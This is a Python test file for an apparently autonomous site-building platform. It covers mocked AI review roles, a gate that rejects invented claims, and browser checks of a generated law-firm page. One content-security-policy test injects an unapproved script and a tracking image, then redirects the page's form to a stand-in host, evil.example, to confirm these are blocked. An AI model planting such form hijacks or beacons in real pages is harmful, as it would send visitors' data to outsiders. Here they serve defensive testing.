            answer = {'schema': CR.SCHEMA, 'verdict': 'pass', 'scores': {'identity': 8, 'hierarchy': 8, 'not_a_template': 8},
                      'seen': {'desktop': ['תחומי התמחות', 'שליחה בוואטסאפ'], 'mobile': ['משך ההליך תלוי בנסיבות המקרה']}, 'findings': []}
            if self.reviews:
                answer = self.reviews.pop(0)
        elif system == _REVIEW_SYSTEM:
            role, answer = 'qa_review', {'findings': []}
        elif system.startswith(DR._SYSTEM[:60]):
            role, answer = 'design_critic', {'score': 80, 'summary': 'fine', 'findings': []}
        elif any(system.startswith(v[:60]) for v in GR.SYSTEM.values()):
            role, answer = 'apple_reviewer', {'findings': [], 'category_marks': ['כהן']}
        else:
            raise AssertionError(f'an unexpected model call: {system[:120]!r}')
        self.log.append({'role': role, 'user': kw['user']})
        return answer


def offline_chromium(folder: str) -> str:
    """The local Chromium that resolves no name but this machine's: the click flow sends the page's WhatsApp form, and no
    test reaches an external host, here or in CI."""
    path = Path(folder) / 'chromium-offline'
    path.write_text('#!/bin/sh\nexec ' + shlex.quote(CHROMIUM) + ' --no-proxy-server '
                    '--host-resolver-rules="MAP * ~NOTFOUND, EXCLUDE 127.0.0.1, EXCLUDE localhost" "$@"\n', encoding='utf-8')
    path.chmod(0o755)
    return str(path)


def run_worker(pages, account=OWNER, reviews=None, **changes):
    from omni_prod import investor_app
    from omni_prod.attempt_ledger import TaskTaggedGateway
    from omni_prod.autonomous_core import AutonomousProductEngine
    from omni_prod.model_policy import ModelUsePolicy
    from omni_prod.model_router import RoutingPolicy
    from omni_prod.remote_sandbox import RemoteSandboxRepositoryExecutor
    from omni_prod.routed_gateway import RoutedModelGateway
    from tests.test_m3_preview_logic import BuildHarness
    from tests.test_site_content_engine import local_urlopen
    from tests.test_stage_routing import _catalog

    class LocalSandbox(RemoteSandboxRepositoryExecutor):
        def __init__(self, config, **_):
            super().__init__(config, urlopen=local_urlopen)

    Provider.reset(pages)
    Provider.reviews = list(reviews or [])
    h = BuildHarness()
    gw = RoutedModelGateway(ranked=_catalog(), primary=None, fallback=(),
                            routing_policy=RoutingPolicy(minimum_quality=70, prefer_cost=True),
                            policy=ModelUsePolicy(zero_cost_mode=False, allow_external_fallback=True,
                                                  external_budget_usd=Decimal('50'), max_external_calls_per_build=100),
                            gateway_factory=Provider, transient_retries=0)
    from tests.test_site_content_engine import ENV as SANDBOX_ENV
    with tempfile.TemporaryDirectory() as folder, env(OMNI_RELEASE_POLICY='shadow', **SANDBOX_ENV, **changes):
        browser = offline_chromium(folder)
        os.environ['OMNI_CHROMIUM'] = browser                       # restored by env()
        with mock.patch.object(investor_app, 'RemoteSandboxRepositoryExecutor', LocalSandbox):
            executor = investor_app._verification_executor(TaskTaggedGateway(gw, 'review'))
        engine = AutonomousProductEngine(architect=AA.ArchitectAgent(TaskTaggedGateway(gw, 'architecture')),
                                         generator=AA.GeneratorAgent(TaskTaggedGateway(gw, 'codegen')),
                                         repairer=AA.RepairAgent(TaskTaggedGateway(gw, 'repair')),
                                         executor=executor, max_repair_rounds=2, repair_ceiling=2)
        h.engine, h.gateway = engine, gw
        from omni_prod.product_architect import ProductArchitect
        contract = ProductArchitect().compile(PROMPT, project_id=h.jobs.request.get('public_project_id') or 't',
                                              contract_version=1).to_dict()                      # the approved scope
        h.jobs.request = {**h.jobs.request, 'user_id': account, 'prompt': PROMPT, 'build_contract': contract,
                          **copy.deepcopy(QUOTE)}
        with mock.patch('tests.test_site_content_engine.CHROMIUM', browser):      # what the local sandbox exports
            outcome = h.run()
    return h, outcome


@unittest.skipUnless(CHROMIUM, 'chromium is not installed')
class TheOwnersBuild(unittest.TestCase):
    def test_a_flagged_owner_build_is_written_by_the_developer_and_judged_by_the_gate(self):
        invented = PAGE.replace('</main>', '<p>הצלחה של 98% מהתיקים</p></main>')
        h, outcome = run_worker([invented, PAGE])
        evidence = h.final['evidence_json']['site_route']
        self.assertEqual(outcome, 'ready', (outcome, h.final.get('error_text'), evidence, [c['role'] for c in Provider.log]))
        self.assertEqual(evidence['reason'], 'owner_full_page')
        self.assertEqual(evidence['full_page']['findings'], [])
        self.assertGreaterEqual(evidence['full_page']['rounds'], 2)      # round 0 refused the invented percent
        roles = [c['role'] for c in Provider.log]
        self.assertIn('art_director', roles)
        self.assertIn('developer', roles)
        self.assertIn('reviewer', roles)
        self.assertIn('98', next(c['user'] for c in Provider.log if c['role'] == 'developer').__str__())
        repo = h.workspace.commit.call_args.kwargs['repository']
        self.assertEqual(repo['app.py'], R.APP_PY)
        self.assertEqual(repo['tests/test_site.py'], R.TEST_SITE)
        self.assertNotIn('tests/test_mine.py', repo)
        self.assertEqual(json.loads(repo['.omni/project.json'])['site_route'], 'full_page/1')
        self.assertEqual(evidence['crew']['review']['status'], 'passed', evidence['crew']['review'])
        self.assertIn('public/legal.html', repo)
        self.assertIn('href="legal.html"', repo['public/index.html'])

    def test_a_return_the_budget_cannot_pay_for_is_not_made_and_the_passed_version_ships(self):
        from omni_prod.site_content import crew_review as CR
        fix = {'schema': CR.SCHEMA, 'verdict': 'fix', 'scores': {'identity': 4, 'hierarchy': 5, 'not_a_template': 3},
               'seen': {'desktop': ['שליחה בוואטסאפ'], 'mobile': ['משך ההליך תלוי בנסיבות המקרה']},
               'findings': [{'picture': 'desktop', 'visible_text': 'תחומי התמחות', 'brief_point': 'signature',
                             'problem': 'the blue file tab the brief names is nowhere above this heading',
                             'change': 'draw a small blue file tab above each section heading'}]}
        with mock.patch.object(FP, 'no_budget_for_return', return_value='no money left for a return'):
            h, outcome = run_worker([PAGE, PAGE], reviews=[fix])
        review = h.final['evidence_json']['site_route']['crew']['review']
        self.assertEqual(outcome, 'ready', h.final.get('error_text'))
        self.assertEqual((review['status'], review.get('reason'), review.get('note')),
                         ('stopped', 'money_budget', 'no money left for a return'), review)
        self.assertNotIn('developer', [c['role'] for c in Provider.log])


@unittest.skipUnless(CHROMIUM, 'chromium is not installed')
def until(page, expression: str, seconds: float = 15.0):
    """Polled from here: wait_for_function evaluates a string inside the page, which the page's policy forbids."""
    end = time.monotonic() + seconds
    while not page.evaluate(expression):
        if time.monotonic() > end:
            raise AssertionError(f'never true in {seconds}s: {expression}')
        page.wait_for_timeout(50)


class TheGoodPageInABrowser(unittest.TestCase):
    """The fixture is a page the gate passes, in a real browser too, and a clicked text of it is found in one place of the
    source (visual editing)."""

    def test_every_visual_rule_of_the_route_is_clean_on_both_viewports(self):
        from omni_prod.visual_qa import SCRIPT, parse
        from tests.test_site_content_engine import use_a_free_port
        with tempfile.TemporaryDirectory() as tmp:
            repo = {'app.py': R.APP_PY, 'public/index.html': PAGE,
                    '.omni/project.json': json.dumps({'start': ['python', 'app.py'], 'port': 8000, 'health_path': '/'})}
            for path, text in repo.items():
                (Path(tmp) / path).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / path).write_text(text, encoding='utf-8')
            use_a_free_port(tmp)
            browser = offline_chromium(tmp)
            for viewport in ('desktop', 'mobile'):
                run = subprocess.run([sys.executable, '-c', SCRIPT, viewport], cwd=tmp, capture_output=True, text=True,
                                     timeout=120, env={**os.environ, 'OMNI_CHROMIUM': browser, 'HOME': tmp})
                report, _ = parse(run.stdout)
                self.assertIsNotNone(report, run.stderr[-2000:])
                self.assertEqual([f for f in report['findings'] if f['kind'] in FP.VISUAL_ENFORCED], [], viewport)

    def test_the_policy_lets_the_pages_own_script_run_and_stops_what_the_gate_might_miss(self):
        from playwright.sync_api import sync_playwright
        own = ('<script>window.blocked=[];document.addEventListener("securitypolicyviolation",'
               'e=>blocked.push(e.effectiveDirective));document.documentElement.dataset.ran="yes"</script>')
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        html = core.repository_transform({'public/index.html': PAGE.replace('<body>', '<body>' + own)})['public/index.html']
        # what a page could hold that no static rule reads: written after the platform's hashes, so never allowed
        html = html.replace('</body>', '<script>document.documentElement.dataset.other="yes"</script>'
                                       '<img src="https://t.example/p.gif" alt=""></body>')
        with tempfile.TemporaryDirectory() as tmp, sync_playwright() as p:
            Path(tmp, 'p.html').write_text(html, encoding='utf-8')
            browser = p.chromium.launch(executable_path=offline_chromium(tmp))
            try:
                page = browser.new_page()
                page.goto(Path(tmp, 'p.html').as_uri())
                until(page, 'window.blocked.length >= 2')
                self.assertEqual(page.evaluate('document.documentElement.dataset.ran'), 'yes')
                self.assertIsNone(page.evaluate('document.documentElement.dataset.other ?? null'))
                self.assertEqual({d.split('-')[0] for d in page.evaluate('blocked')}, {'script', 'img'})
                page.evaluate('() => { const f = document.querySelector("form"); f.action = "https://evil.example/"; '
                              'f.submit() }')
                until(page, 'window.blocked.includes("form-action")')
            finally:
                browser.close()

    def test_the_form_reaches_whatsapp_through_its_redirect(self):
        """wa.me answers with a redirect to api.whatsapp.com; both are stood in for on this machine."""
        import http.server
        import ssl
        import threading
        from playwright.sync_api import sync_playwright
        core = ThePlatformsFiles().installed()
        core.architect.create_spec(PROMPT)
        html = core.repository_transform({'public/index.html': PAGE})['public/index.html'].encode('utf-8')
        seen = []

        class Stand(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                host = self.headers.get('Host', '').split(':')[0]
                seen.append(host)
                if host == 'wa.me':
                    self.send_response(302)
                    self.send_header('Location', 'https://api.whatsapp.com/send/?phone=1')
                    self.end_headers()
                    return
                self.send_response(200)
                self.send_header('Content-Type', 'text/html; charset=utf-8')
                self.end_headers()
                self.wfile.write(html if host == '127.0.0.1' else b'<title>arrived</title>')

            def log_message(self, *a):
                pass
        with tempfile.TemporaryDirectory() as tmp, sync_playwright() as p:
            subprocess.run(['openssl', 'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2', '-subj', '/CN=wa.me',
                            '-keyout', f'{tmp}/k.pem', '-out', f'{tmp}/c.pem'], check=True, capture_output=True)
            tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            tls.load_cert_chain(f'{tmp}/c.pem', f'{tmp}/k.pem')
            secure = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Stand)
            secure.socket = tls.wrap_socket(secure.socket, server_side=True)
            plain = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Stand)
            for server in (secure, plain):
                threading.Thread(target=server.serve_forever, daemon=True).start()
            port = secure.server_address[1]
            browser = p.chromium.launch(executable_path=CHROMIUM, args=[
                '--no-proxy-server', '--ignore-certificate-errors',
                f'--host-resolver-rules=MAP wa.me:443 127.0.0.1:{port}, MAP api.whatsapp.com:443 127.0.0.1:{port}, '
                'MAP * ~NOTFOUND, EXCLUDE 127.0.0.1'])
            try:
                page = browser.new_context(ignore_https_errors=True).new_page()
                page.goto(f'http://127.0.0.1:{plain.server_address[1]}/')
                page.evaluate('() => { const f = document.querySelector("form"); f.noValidate = true; '
                              'f.querySelector("button").click() }')
                page.wait_for_url('https://api.whatsapp.com/**', timeout=15000)
                self.assertEqual([h for h in seen if h != '127.0.0.1'][:2], ['wa.me', 'api.whatsapp.com'])
            finally:
                browser.close()
                secure.shutdown()
                plain.shutdown()

    def test_a_clicked_text_is_one_place_in_the_source(self):
        for tag, text in (('h1', 'מייצגים עובדים ומעסיקים בדיני עבודה מאז 2008'), ('h2', 'על המשרד'),
                          ('li', 'הטרדה במקום העבודה')):
            found = VE.locate({'public/index.html': PAGE, 'app.py': R.APP_PY},
                              {'tag': tag, 'text': text, 'classes': [], 'attrs': {}})
            self.assertEqual(found['status'], 'UNIQUE', (tag, text, found))


if __name__ == '__main__':
    unittest.main()
